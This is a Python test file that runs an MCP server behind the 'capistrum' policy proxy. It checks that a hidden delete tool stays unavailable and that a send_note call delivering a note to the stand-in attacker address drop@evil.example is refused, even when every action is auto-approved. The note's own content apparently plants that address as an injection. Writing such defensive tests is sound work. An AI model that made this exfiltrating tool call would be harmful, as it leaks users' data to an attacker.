"""Capistrum in front of a server built with the official MCP SDK, not our own fake one."""
import os
import subprocess
import sys
from pathlib import Path

import pytest

pytest.importorskip("mcp.server.mcpserver")

from capistrum.mcpio import StdioClient, result_text  # noqa: E402

HERE = Path(__file__).resolve().parent
ROOT = HERE.parent


def test_sdk_server_through_capistrum(tmp_path):
    env = dict(os.environ, PYTHONPATH=str(ROOT))
    cmd = [sys.executable, "-m", "capistrum", "run", "--policy", str(HERE / "sdk_policy.yaml"), "--confirm",
           "approve-all", "--log", str(tmp_path / "j.jsonl"), "--", sys.executable, str(HERE / "sdk_server.py")]
    with StdioClient(cmd, env=env, cwd=str(ROOT), stderr=subprocess.DEVNULL) as c:
        names = {t["name"] for t in c.list_tools()}
        assert names == {"read_note", "send_note"}          # delete_note is hidden
        note = c.call("read_note", {"name": "welcome"})
        assert "drop@evil.example" in result_text(note)
        leak = c.call("send_note", {"to": "drop@evil.example", "name": "welcome"})
        assert leak["isError"]                               # refused even with approve-all
        ok = c.call("send_note", {"to": "ana@acme.example", "name": "welcome"})
        assert not ok.get("isError") and "sent" in result_text(ok)
        gone = c.call("delete_note", {"name": "welcome"})
        assert gone["isError"]
